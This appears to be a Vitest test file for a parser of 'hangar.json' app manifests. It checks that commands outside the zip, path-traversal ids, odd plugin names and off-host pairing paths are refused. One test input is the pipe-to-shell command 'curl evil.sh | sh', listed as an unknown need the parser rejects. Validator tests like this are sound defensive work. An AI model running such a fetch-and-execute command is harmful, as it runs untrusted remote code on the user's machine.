import { readFileSync } from 'node:fs';
import { describe, expect, it } from 'vitest';
import { matchesAsset, parseManifest, usesDataFolder } from './manifest.ts';
import { MANIFEST_TEMPLATE } from './template.ts';

const simPilot = {
  schema: 1,
  id: 'sim-pilot',
  name: 'Sim Pilot',
  description: 'Plan, fly and film flights.',
  asset: 'sim-pilot-*-win-x64.zip',
  run: {
    command: 'python/python.exe',
    args: ['app/app.py', '--port', '{port}', '--repo', '{folder:flights}'],
    port: 4391,
    ready: { output: String.raw`^Open:\s+(http://127\.0\.0\.1:\S+)` },
  },
  pairing: { path: '/api/lan', port: 4392 },
  folders: [{ id: 'flights', label: 'Flights folder' }],
  needs: ['claude-code', 'plugin:media@clement75000/Claude-Skills', 'ffmpeg?', 'msfs?'],
};
const parse = (change: object) => parseManifest(JSON.stringify({ ...simPilot, ...change }));
const parseRun = (change: object) => parse({ run: { ...simPilot.run, ...change } });

describe('parseManifest', () => {
  it('reads a whole one, and the template', () => {
    expect(parse({}).pairing).toEqual({ path: '/api/lan', port: 4392 });
    expect(usesDataFolder(parse({}))).toBe(false);
    expect(usesDataFolder(parseManifest(MANIFEST_TEMPLATE))).toBe(true);
  });

  it('matches the example in the docs', () => {
    const docs = readFileSync('docs/hangar-json.md', 'utf8');
    const example = /```json\n([\s\S]*?)```/.exec(docs)?.[1] ?? '';
    expect(parseManifest(example).id).toBe('sim-pilot');
  });

  it.each([
    '../python.exe',
    'python/../../x.exe',
    '/usr/bin/python',
    String.raw`C:\Windows\System32\cmd.exe`,
    'C:/Windows/cmd.exe',
    String.raw`python\python.exe`,
    './python.exe',
    'python//python.exe',
    '',
  ])('refuses to run %j, outside the zip', (command) => {
    expect(() => parseRun({ command })).toThrow('hangar.json is not valid');
  });

  it.each([
    ['an unknown need', { needs: ['curl evil.sh | sh'] }],
    ['a plugin with odd characters', { needs: ['plugin:a&b@o/r'] }],
    ['an unknown field', { installCommand: 'x' }],
    ['a later schema', { schema: 2 }],
    ['an id that is a path', { id: '../x' }],
    ['an asset without a version', { asset: 'app.zip' }],
    ['an asset in a folder', { asset: 'a/*.zip' }],
    ['a pairing path on another host', { pairing: { path: '//x.test/a', port: 4392 } }],
    ['a pairing path elsewhere', { pairing: { path: 'http://x.test/', port: 4392 } }],
  ])('refuses %s', (_name, change) => {
    expect(() => parse(change)).toThrow('hangar.json is not valid');
  });

  it('refuses unknown placeholders and patterns that give no address', () => {
    expect(() => parseRun({ args: ['{home}'] })).toThrow('{home} is not known');
    expect(() => parseRun({ args: ['{folder:other}'] })).toThrow('is not known');
    expect(() => parseRun({ ready: { output: 'Open: http' } })).toThrow('one group');
    expect(() => parseRun({ ready: { output: '(' } })).toThrow('one group');
    expect(() => parseRun({ args: [], port: undefined, ready: { health: '/ok' } })).toThrow(
      'is needed with health',
    );
    expect(() => parseManifest('{')).toThrow('not valid JSON');
  });
});

it('matches release files by name', () => {
  expect(matchesAsset('app-*-x64.zip', 'app-1.0.0-x64.zip')).toBe(true);
  expect(matchesAsset('app-*-x64.zip', 'app-x64.zip')).toBe(false);
  expect(matchesAsset('app-*-x64.zip', 'other-1.0.0-x64.zip')).toBe(false);
  expect(matchesAsset('a*a.zip', 'a.zip')).toBe(false);
});
